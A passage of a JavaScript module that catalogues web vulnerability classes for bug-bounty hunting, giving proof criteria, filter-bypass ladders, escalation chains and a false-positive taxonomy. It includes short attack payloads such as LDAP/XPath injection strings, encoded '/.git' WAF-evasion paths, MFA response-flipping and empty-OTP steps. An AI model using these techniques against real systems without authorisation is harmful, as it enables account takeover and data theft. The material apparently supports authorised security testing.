      { to: 'Critical', how: 'the token is not invalidated on use, so it can be replayed after the victim changes the password' },
    ],
    refs: [
      'HackerOne 9th Hacker-Powered Security Report (2025/2026), financial-services section: IDOR escalated to full account takeover in 40-70% of cases; password reset was the single most dangerous vector',
      'PortSwigger: host header injection in password reset',
    ],
  },

  {
    id: 'mfa-bypass',
    class: 'MFA bypass (response manipulation or flow skip)',
    cwe: 'CWE-287',
    severity: 'Critical',
    scenario:
      'A login that gates on a client-visible boolean (`mfa_required: true`), a '
      + 'second step reachable by URL, or a verify endpoint that accepts an empty '
      + 'code.',
    confirm:
      'A session is minted for a protected account without a valid second factor, '
      + 'proven by reading an authenticated endpoint with that session.',
    reject:
      'The login answers 200 but the session is unauthenticated (a redirect to login, '
      + 'a 401 on every protected route). A 200 is not a session.',
    bypass: [
      { when: 'the gate is a JSON boolean', do: 'flip mfa_required/next_step/requires_otp in the response with a proxy and continue the flow' },
      { when: 'the second step has its own URL', do: 'navigate straight to /dashboard after step one; client-side routing is not an authorization check' },
      { when: 'the verify endpoint takes a code', do: 'empty string, null, 000000, and a code from your own account - an OTP not bound to the session is a bypass' },
      { when: 'a recovery or remember-device path exists', do: 'test the weaker path: recovery codes are often not rate limited and not bound' },
    ],
    chains: [{ to: 'Critical', how: 'the account has payouts, admin rights, or SSO into other tenants' }],
    refs: ['HackerOne: response-manipulation MFA bypass reports are consistently Critical'],
  },

  {
    id: 'graphql-suggestions',
    class: 'GraphQL schema disclosure via field suggestions',
    cwe: 'CWE-200',
    severity: 'Low',
    scenario:
      'Introspection is disabled (the "we hardened it" state), but the server still '
      + 'answers a misspelled field with `Did you mean "user", "users"?`.',
    confirm:
      'A misspelled field returns concrete sibling field or type names, and those '
      + 'names work in a follow-up query.',
    reject:
      'A generic "Cannot query field" with no suggestion list - that is the correct '
      + 'behaviour and returns nothing an attacker did not already know.',
    bypass: [
      { when: 'introspection is blocked by a WAF string match', do: 'POST a persisted-query id, a GET with ?query=, or a multipart body - the block is on the literal' },
      { when: 'suggestions are rate limited', do: 'batch every guess into one aliased document; one request, many guesses' },
    ],
    chains: [{ to: 'High', how: 'the recovered field names expose an unauthenticated mutation (userUpdate, adminGrant)' }],
    refs: ['PortSwigger: GraphQL field suggestions as an introspection substitute'],
  },

  {
    id: 'subdomain-takeover',
    class: 'Subdomain takeover (dangling DNS record)',
    cwe: 'CWE-350',
    severity: 'High',
    scenario:
      'A CNAME or A record points at a deprovisioned SaaS resource (S3, GitHub '
      + 'Pages, Heroku, Azure, Shopify, Fastly) that still resolves.',
    confirm:
      'The record resolves to a provider edge that answers "no such bucket / no such '
      + 'app" and you can claim that name on the provider, then serve your own '
      + 'content from the target hostname.',
    reject:
      'The record resolves to a live origin you do not control, or the provider '
      + 'refuses the name. A 404 from the target itself is not a takeover.',
    bypass: [
      { when: 'the bucket name is taken', do: 'check every provider the CNAME could belong to before calling it dead' },
      { when: 'the target has a wildcard', do: 'enumerate a deeper label (a.b.target.example) - wildcard NS with a dangling deeper record still takes over' },
    ],
    chains: [
      { to: 'Critical', how: 'the hostname is in the cookie scope (Domain=.target.example) - session theft and CSP bypass' },
      { to: 'High', how: 'the hostname is allowlisted for OAuth redirect_uri or CORS' },
    ],
    refs: ['HackerOne: subdomain takeover pays $500-5,000 alone and Critical when it is in cookie or OAuth scope'],
  },

  {
    id: 'vcs-exposure',
    class: 'Exposed VCS or build artefact (.git, .svn, .env, source map)',
    cwe: 'CWE-538',
    severity: 'High',
    scenario:
      'A deploy that shipped the working directory: /.git/HEAD answers 200, '
      + '/.env reads, a .map file returns sourcesContent.',
    confirm:
      'The artefact is reconstructable into source, and the source or env carries a '
      + 'live credential or a route the running app does not advertise.',
    reject:
      'The file is a 404, a SPA catch-all HTML page, or an empty mock. /.git/HEAD '
      + 'returning your index.html is not exposure - verify the content type and body.',
    bypass: [
      { when: 'the directory is blocked but files are not', do: '/.git/HEAD, /.git/config, /.git/logs/HEAD directly - the block is often on the directory index only' },
      { when: 'the WAF matches /.git', do: '/.git%2fHEAD, //.git/HEAD, /.git/./HEAD, /GIT/HEAD on a case-insensitive FS' },
      { when: 'only the map is reachable', do: 'pull sourcesContent - the TS/JSX source is usually as good as the repo' },
    ],
    chains: [
      { to: 'Critical', how: 'the .env or the source carries an admin key, a DB URL, or a signing secret' },
      { to: 'High', how: 'the source names an unlinked admin route or a debug switch' },
    ],
    refs: ['HackerOne core ineligible: bare version disclosure is invalid - exposure of a *secret* is not'],
  },

  {
    id: 'api-key-in-js',
    class: 'Secret in client-side bundle',
    cwe: 'CWE-798',
    severity: 'High',
    scenario:
      'A SPA bundle (or a source map) ships an AWS, Stripe, Google, Slack, GitHub or '
      + 'private key that the front end uses.',
    confirm:
      'The credential is live and scoped wider than a public browser key: it reads '
      + 'or writes data you should not reach. A publishable Stripe key is by design '
      + 'public; a sk_live_ key is not.',
    reject:
      'A public-by-design key (Stripe pk_, Google Maps browser key with referrer '
      + 'restrictions, Firebase apiKey with rules enforced). Report those and you get '
      + 'a duplicate or an informative.',
    bypass: [
      { when: 'the bundle is minified and the key is split', do: 'grep the source map, the .map sourcesContent, and the chunks the router lazy-loads' },
      { when: 'the key looks rotated', do: 'test it read-only against the provider before reporting; a dead key is a duplicate' },
    ],
    chains: [
      { to: 'Critical', how: 'the key is an AWS AKIA with iam: or s3: on a bucket holding customer data' },
      { to: 'High', how: 'the key is a service-role Supabase/Firebase key that bypasses row-level security' },
    ],
    refs: ['HackerOne: leaked AWS keys in JS bundles are the most common Critical-severity secret finding'],
  },

  {
    id: 'session-fixation',
    class: 'Session fixation / missing rotation on privilege change',
    cwe: 'CWE-384',
    severity: 'High',
    scenario:
      'A pre-auth session id that survives login, or a session that is not rotated '
      + 'when the password, email or MFA state changes.',
    confirm:
      'A session id minted before authentication still reaches authenticated '
      + 'endpoints after the victim logs in, or an old session survives a password '
      + 'change.',
    reject:
      'The cookie is reissued on login (a new value in Set-Cookie). Idle session '
      + 'reuse without a privilege change is normal behaviour, not a finding.',
    bypass: [
      { when: 'the cookie is HttpOnly and rotated on login', do: 'check the reset and MFA paths - rotation is often implemented only on the login handler' },
      { when: 'a remember-me cookie exists', do: 'that token is the real session; test whether it is revoked on password change' },
    ],
    chains: [{ to: 'Critical', how: 'the un-rotated token is also a password-reset or invite token the attacker can pre-seed' }],
    refs: ['OWASP: session fixation requires the attacker to pre-set a value, so prove the pre-set path'],
  },

  {
    id: 'business-logic-negative',
    class: 'Business logic: negative quantity / price tampering',
    cwe: 'CWE-840',
    severity: 'High',
    scenario:
      'A cart or transfer that trusts a client-supplied quantity, price, currency '
      + 'or fee, with no server-side recomputation.',
    confirm:
      'The persisted order total is the tampered value, and the checkout/credit path '
      + 'accepts it - a negative quantity that credits the account is the classic.',
    reject:
      'The server recomputes on the next step (the cart echoes -1 but checkout recalculates). '
      + 'Prove the *charged* amount, not the echoed one, and never complete a real payment.',
    bypass: [
      { when: 'the price is validated', do: 'a negative quantity, a fractional quantity (0.0001), a currency swap, or an integer overflow on a coupon stack' },
      { when: 'the flow blocks negatives', do: 'send the value twice (race), or use a refund path that assumes a positive original' },
      { when: 'the client sends a total', do: 'omit the field - a missing key often binds to 0 rather than being rejected' },
    ],
    chains: [{ to: 'Critical', how: 'the credit is cashable or repeatable without a limit - that is a direct financial loss' }],
    refs: ['HackerOne: price manipulation and negative-quantity reports are High-to-Critical and routinely pay'],
  },

  {
    id: 'ldap-xpath-injection',
    class: 'LDAP / XPath injection (auth filter)',
    cwe: 'CWE-90',
    severity: 'High',
    scenario:
      'An internal tool or enterprise login that builds an LDAP search filter or an '
      + 'XPath from the username field.',
    confirm:
      'A filter metacharacter changes the result: `*)(uid=*` authenticates without a '
      + 'password, or an XPath `\' or \'1\'=\'1` returns the whole document.',
    reject:
      'The server escapes the metacharacters, so the payload lands as a literal and '
      + 'the login fails normally. Also invalid: an error page that echoes the filter '
      + 'but returns no record.',
    bypass: [
      { when: 'parentheses are filtered', do: 'use the wildcard form (*)(|(uid=*)) and an encoded NUL, or move the injection to the second filter field' },
      { when: 'the filter escapes ( ) * \\\\', do: 'inject into the attribute name or the base DN instead of the value' },
    ],
    chains: [{ to: 'Critical', how: 'the bind succeeds as an admin DN and the tool exposes a directory write' }],
    refs: ['PortSwigger: LDAP injection in authentication filters'],
  },

  {
    id: 'dependency-confusion',
    class: 'Dependency confusion / dependency chain',
    cwe: 'CWE-829',
    severity: 'Critical',
    scenario:
      'A build that resolves an internal package name from a public registry, or a '
      + 'CI job that installs from a lockfile an attacker can influence.',
    confirm:
      'A package with the internal name installs from the public registry into the '
      + 'project\'s dependency graph, and the build runs its install script.',
    reject:
      'The scope is registry-pinned, or the internal name is already taken on the '
      + 'public registry (no squat possible). Do not publish to a real registry during '
      + 'testing - the proof is the resolution, not a live package.',
    bypass: [
      { when: 'the scope is published', do: 'look for an unscoped transitive name in package.json / requirements.txt / pom.xml' },
      { when: 'a lockfile exists', do: 'check whether CI regenerates the lock (npm install) rather than honouring it (npm ci) - only the former is reachable' },
    ],
    chains: [{ to: 'Critical', how: 'the install script runs in CI with the deploy credentials' }],
    refs: ['HackerOne: dependency confusion reports against CI pipelines are consistently Critical'],
  },

  {
    id: 'websocket-hijack',
    class: 'Cross-site WebSocket hijacking',
    cwe: 'CWE-1385',
    severity: 'High',
    scenario:
      'A WS endpoint that authenticates from the cookie and does not check Origin, '
      + 'carrying messages that read account data.',
    confirm:
      'A page on your origin opens the socket with the victim\'s cookie and receives '
      + 'their messages - the handshake succeeds cross-origin and the stream carries '
      + 'data.',
    reject:
      'The handshake is rejected for a foreign Origin, or the socket is token-authenticated '
      + 'from a header a browser cannot set. A socket that opens but only echoes is not '
      + 'a hijack.',
    bypass: [
      { when: 'Origin is checked', do: 'test a null Origin, a same-site subdomain you control, and a missing Origin header' },
      { when: 'the token is in the query string', do: 'look for a log or Referer leak of the handshake URL, then replay it' },
    ],
    chains: [{ to: 'Critical', how: 'the socket carries a password change or a payment action, so the victim\'s session performs it' }],
    refs: ['PortSwigger: cross-site WebSocket hijacking'],
  },
];

/* ------------------------------------------------------------------ *
 * False-positive taxonomy
 * ------------------------------------------------------------------ *
 * A case library tells you what to hunt. This tells you *when to stop*.
 * Every entry is a class that closes as invalid/duplicate/informational in
 * practice, the reason it does, and the one piece of evidence that flips it
 * into a real finding. Source of the "closes" verdicts: HackerOne's Core
 * Ineligible Findings list (May 2025), plus program policies that restate it.
 *
 * Shape:
 *   id       slug for the FP class
 *   class    what gets filed
 *   closes   the verdict an operator should expect (invalid | informative |
 *            duplicate | out-of-scope | noisy)
 *   because  the triager's actual reasoning
 *   flip     the evidence that turns it into payable work
 *   test     what to run before filing, so you never send the invalid version
 */

const FALSE_POSITIVES = [
  {
    id: 'self-xss',
    class: 'Self-XSS (payload must be pasted by the victim)',
    closes: 'invalid',
    because: 'The victim attacks themselves; there is no privilege boundary crossed.',
    flip: 'Chain it: a stored field filled from an attacker-controlled source, or a login/CSRF that makes the victim paste without noticing.',
    test: 'Can a second account cause the payload to appear without the victim typing it? If no, do not file.',
  },
  {
    id: 'self-dos',
    class: 'Self-DoS / resource exhaustion on your own session',
    closes: 'invalid',
    because: 'Hazardous testing class; impact lands on the reporter, not the service.',
    flip: 'A single request that degrades service for other users, demonstrated with a canary account.',
    test: 'Does the effect survive logout and hit a different account? If no, do not file.',
  },
  {
    id: 'clickjacking-nosensitive',
    class: 'Clickjacking on a page with no sensitive action',
    closes: 'invalid',
    because: 'Framing a page that changes nothing is not a vulnerability.',
    flip: 'Frame a page that changes email, password, MFA, payout, or grants an OAuth app.',
    test: 'Name the exact state-changing action inside the frame. If you cannot, do not file.',
  },
  {
    id: 'csrf-nosensitive',
    class: 'CSRF on logout / newsletter / non-sensitive form',
    closes: 'invalid',
    because: 'Core ineligible: no sensitive action, no impact.',
    flip: 'The same missing token on a password, email, or MFA change.',
    test: 'Does the forged request change something a victim would report as compromise?',
  },
  {
    id: 'cors-permissive',
    class: 'CORS reflects any origin (no credentials, no data behind it)',
    closes: 'informative',
    because: 'A permissive header without credentialed, sensitive data is a config opinion.',
    flip: 'ACAO reflects your origin AND ACAC:true AND the response carries the victim\'s PII or a token, proven with a second account.',
    test: 'Send the request with the victim cookie and look for data an attacker origin could read. No data, no finding.',
  },
  {
    id: 'version-disclosure',
    class: 'Version banner / stack trace / descriptive error',
    closes: 'informative',
    because: 'Software version disclosure and descriptive errors are explicitly ineligible without a matching exploit.',
    flip: 'The version maps to a known CVE you then exploit on the same host.',
    test: 'Do you have a working exploit for that exact version? If no, it is reconnaissance, not a finding.',
  },
  {
    id: 'open-redirect-alone',
    class: 'Open redirect with no chained impact',
    closes: 'informative',
    because: 'Core ineligible unless additional impact is demonstrated.',
    flip: 'The redirect carries an OAuth code/token, a reset token, or lands inside a trusted-iframe flow.',
    test: 'Does the Location carry grant or reset material? If no, it is a Low at best and often closed.',
  },
  {
    id: 'missing-headers',
    class: 'Missing CSP / HSTS / XFO / HttpOnly / Secure',
    closes: 'informative',
    because: 'Hardening best practice, not a vulnerability.',
    flip: 'The missing header is the only thing preventing a demonstrated XSS, MITM session theft, or framing of a sensitive action.',
    test: 'Write the exploit that the header would have stopped, then file the exploit, not the header.',
  },
  {
    id: 'csp-opinion',
    class: 'CSP present but "weak" (unsafe-inline, wildcard)',
    closes: 'informative',
    because: 'CSP configuration opinions are ineligible.',
    flip: 'A concrete bypass payload that executes despite the policy, on a page with a real sink.',
    test: 'Does your payload actually run in a browser under that policy? If untested, do not file.',
  },
  {
    id: 'rate-limit',
    class: 'Missing rate limit / brute force "possible"',
    closes: 'informative',
    because: 'Most rate-limiting issues are ineligible; the impact is hypothetical.',
    flip: 'You demonstrate a successful brute force against a real account with a bounded, authorised sample, or an OTP bypass.',
    test: 'Do you have a hit, not a theory? A 200 after 100 wrong passwords is not a hit.',
  },
  {
    id: 'tls-config',
    class: 'TLS/SSL configuration (protocol version, cipher, pinning)',
    closes: 'informative',
    because: 'Explicitly ineligible hardening class.',
    flip: 'Nothing at the report level - this is a scanner output, not an engagement finding.',
    test: 'Do not file. Track it as hardening in the internal report only.',
  },
  {
    id: 'email-auth',
    class: 'Missing SPF / DKIM / DMARC',
    closes: 'informative',
    because: 'Optional email security feature; ineligible without a delivered spoof.',
    flip: 'A spoofed message from the target domain is accepted by a major provider, with headers as evidence.',
    test: 'Did the spoof actually land in an inbox? Screenshots of DNS records are not impact.',
  },
  {
    id: 'spa-catchall',
    class: 'SPA catch-all 200 mistaken for access',
    closes: 'invalid',
    because: 'The route returns index.html for everything; a 200 is routing, not authorization.',
    flip: 'The body contains the protected object\'s distinct data, proven against a fabricated id.',
    test: 'Always request a non-existent id first. Same body = catch-all.',
  },
  {
    id: '403-vs-401',
    class: '"403 changed to 200" with no content difference',
    closes: 'invalid',
    because: 'The status changed but the body is the denial page or an empty shell.',
    flip: 'The 200 response carries the protected content, byte-comparable to the owner\'s view.',
    test: 'Diff the body against the authenticated owner response. No distinct data, no finding.',
  },
  {
    id: 'idor-public-object',
    class: 'Object id is enumerable but the object is public by design',
    closes: 'invalid',
    because: 'Public content has no authorization boundary to break.',
    flip: 'The same endpoint also serves a private object (draft, other tenant, unlisted) that you read cross-account.',
    test: 'Is the object meant to be public (a published post, a marketing page)? Then it is not IDOR.',
  },
  {
    id: 'graphql-introspection-alone',
    class: 'GraphQL introspection enabled in production',
    closes: 'informative',
    because: 'Commonly accepted as informational unless a sensitive field or mutation is exposed.',
    flip: 'Introspection reveals an unauthenticated mutation or a field returning another tenant\'s data.',
    test: 'Name the field that leaks or the mutation that writes. If you cannot, it is a note.',
  },
  {
    id: 'user-enumeration',
    class: 'Username/email enumeration via login or reset',
    closes: 'informative',
    because: 'Usually ineligible alone; impact is assumed, not shown.',
    flip: 'Enumeration feeds a real takeover path (unbounded reset spam to a target, or a differential that leaks account state).',
    test: 'Does the enumeration unlock a second step? Alone, it is a Low or a closed report.',
  },
  {
    id: 'autocomplete-password',
    class: 'Password field autocomplete / no paste-block / NotPwned check',
    closes: 'informative',
    because: 'UX-level hardening opinion.',
    flip: 'Nothing - this belongs in the internal hardening list.',
    test: 'Do not file.',
  },
  {
    id: 'ai-slop',
    class: 'Unverified scanner/AI output ("possible SSRF", template text)',
    closes: 'invalid',
    because: 'Programs now reject reports that show a payload but no observed effect; 2025 saw mass AI-slop submissions.',
    flip: 'Reproduce the effect with a control request and paste both responses.',
    test: 'Do you have the response that proves it AND the control that proves it is not a catch-all? If either is missing, do not file.',
  },
  {
    id: 'third-party',
    class: 'Vulnerability in a third-party asset not owned by the program',
    closes: 'out-of-scope',
    because: 'Policies exclude third-party assets; the vendor is the right recipient.',
    flip: 'The program explicitly lists the asset, or the bug is in how the target *integrates* the third party (e.g. a key leak).',
    test: 'Read the policy asset list before testing. A shared hosting IP is not the program\'s asset.',
  },
  {
    id: 'outdated-browser',
    class: 'Only reproducible on EOL browsers / OS',
    closes: 'invalid',
    because: 'Unsupported-client issues are ineligible.',
    flip: 'The same primitive works on a current browser with a different payload.',
    test: 'Reproduce on the current stable channel first.',
  },
  {
    id: 'physical-access',
    class: 'Requires physical device access',
    closes: 'out-of-scope',
    because: 'Ineligible unless the program explicitly scopes physical testing.',
    flip: 'A remote path to the same data (a sync API, a backup endpoint).',
    test: 'Is there a network-reachable equivalent? If no, do not file.',
  },
  {
    id: 'duplicate-already-fixed',
    class: 'Already reported / already fixed',
    closes: 'duplicate',
    because: 'Timing and novelty, not validity.',
    flip: 'A different, still-present primitive on the same feature, or a variant the first fix missed.',
    test: 'Check the program\'s disclosed reports and the changelog before spending a day on a well-known bug.',
  },
  {
    id: 'no-impact-chain',
    class: 'Real bug, no demonstrated impact',
    closes: 'informative',
    because: 'The single most common closure: the primitive is real, the consequence is asserted.',
    flip: 'One sentence of evidence: "attacker session reads victim email", "order total becomes -$500", "admin panel renders".',
    test: 'Write the impact line before the report title. If you cannot fill it with observed evidence, keep hunting.',
  },
];

/* ------------------------------------------------------------------ *
 * Indexes and query
 * ------------------------------------------------------------------ */

const BY_ID = new Map(CASES.map((entry) => [entry.id, entry]));

const BY_SEVERITY = (() => {
  const map = new Map(SEVERITY_ORDER.map((s) => [s, []]));
  for (const entry of CASES) map.get(entry.severity).push(entry);
  return map;
})();

/** Every case at or above a severity, most severe first. */
function atLeast(severity = 'Low') {
  const floor = severityRank(severity);
  return CASES
    .filter((entry) => severityRank(entry.severity) >= floor)
    .sort((a, b) => severityRank(b.severity) - severityRank(a.severity));
}

/** Free-text search across the fields a hunter actually types. */
function search(query = {}, limit = 50) {
  const q = String(query.q || '').trim().toLowerCase();
  const wantClass = String(query.class || '').trim().toLowerCase();
  const wantSeverity = String(query.severity || '').trim();
  let rows = CASES;
  if (wantSeverity) {
    const floor = severityRank(wantSeverity);
    rows = rows.filter((entry) => severityRank(entry.severity) >= floor);
  }
  if (wantClass) {
    rows = rows.filter((entry) => String(entry.class).toLowerCase().includes(wantClass));
  }
  if (q) {
    rows = rows.filter((entry) => {
      const hay = [
        entry.id, entry.class, entry.cwe, entry.severity,
        entry.scenario, entry.confirm, entry.reject,
        ...(entry.bypass || []).map((b) => `${b.when} ${b.do}`),
        ...(entry.chains || []).map((c) => c.how),
        ...(entry.refs || []),
      ].join(' ').toLowerCase();
      return hay.includes(q);
    });
  }
  return rows
    .sort((a, b) => severityRank(b.severity) - severityRank(a.severity))
    .slice(0, Math.max(1, Math.min(200, Number(limit) || 50)));
}

function get(id) {
  return BY_ID.get(String(id || '').trim().toLowerCase()) || null;
}

/**
 * The bypass ladder for a case, with the filter condition that selects each
 * rung. A hunter who has already observed the filter asks for this instead of
 * re-reading the whole record.
 */
function bypassesFor(id, observed = '') {
  const entry = get(id);
  if (!entry) return [];
  const needle = String(observed || '').trim().toLowerCase();
  const ladder = entry.bypass || [];
  if (!needle) return ladder;
  return ladder.filter((step) => `${step.when} ${step.do}`.toLowerCase().includes(needle));
}

/** The case as the operator pastes it into a report or a ticket. */
function brief(id) {
  const entry = get(id);
  if (!entry) return null;
  const lines = [
    `${entry.class} (${entry.cwe}) - ${entry.severity}`,
    '',
    `Scenario: ${entry.scenario}`,
    `Proof:    ${entry.confirm}`,
    `Negative: ${entry.reject}`,
  ];
  if (entry.bypass && entry.bypass.length) {
    lines.push('', 'Bypass ladder (cheapest first):');
    entry.bypass.forEach((step, i) => lines.push(`  ${i + 1}. ${step.when} -> ${step.do}`));
  }
  if (entry.chains && entry.chains.length) {
    lines.push('', 'Escalation:');
    entry.chains.forEach((chain) => lines.push(`  - ${chain.to}: ${chain.how}`));
  }
  if (entry.refs && entry.refs.length) {
    lines.push('', 'References:');
    entry.refs.forEach((ref) => lines.push(`  - ${ref}`));
  }
  return lines.join('\n');
}

function counts() {
  const bySeverity = {};
  for (const s of SEVERITY_ORDER) bySeverity[s] = (BY_SEVERITY.get(s) || []).length;
  return {
    total: CASES.length,
    bySeverity,
    bypassRungs: CASES.reduce((sum, entry) => sum + (entry.bypass || []).length, 0),
    chains: CASES.reduce((sum, entry) => sum + (entry.chains || []).length, 0),
    falsePositives: FALSE_POSITIVES.length,
  };
}

/**
 * False-positive lookup. Two ways an operator reaches it: by the class they
 * are about to file (`search`) or by the verdict they got (`closes`).
 */
function falsePositive(query = {}, limit = 50) {
  const q = String(query.q || '').trim().toLowerCase();
  const closes = String(query.closes || '').trim().toLowerCase();
  let rows = FALSE_POSITIVES;
  if (closes) rows = rows.filter((entry) => entry.closes === closes);
  if (q) {
    rows = rows.filter((entry) => [
      entry.id, entry.class, entry.closes, entry.because, entry.flip, entry.test,
    ].join(' ').toLowerCase().includes(q));
  }
  return rows.slice(0, Math.max(1, Math.min(200, Number(limit) || 50)));
}

/** The pre-filing gate: does this report clear the invalid-close bar? */
function fpCheck(id) {
  const entry = FALSE_POSITIVES.find((row) => row.id === String(id || '').trim().toLowerCase());
  if (!entry) return null;
  return [
    `${entry.class} — closes as ${entry.closes}`,
    '',
    `Why:  ${entry.because}`,
    `Flip: ${entry.flip}`,
    `Test: ${entry.test}`,
  ].join('\n');
}

module.exports = {
  CASES,
  FALSE_POSITIVES,
  SEVERITY_ORDER,
  severityRank,
  escalate,
  atLeast,
  search,
  get,
  bypassesFor,
  brief,
  counts,
  falsePositive,
  fpCheck,
};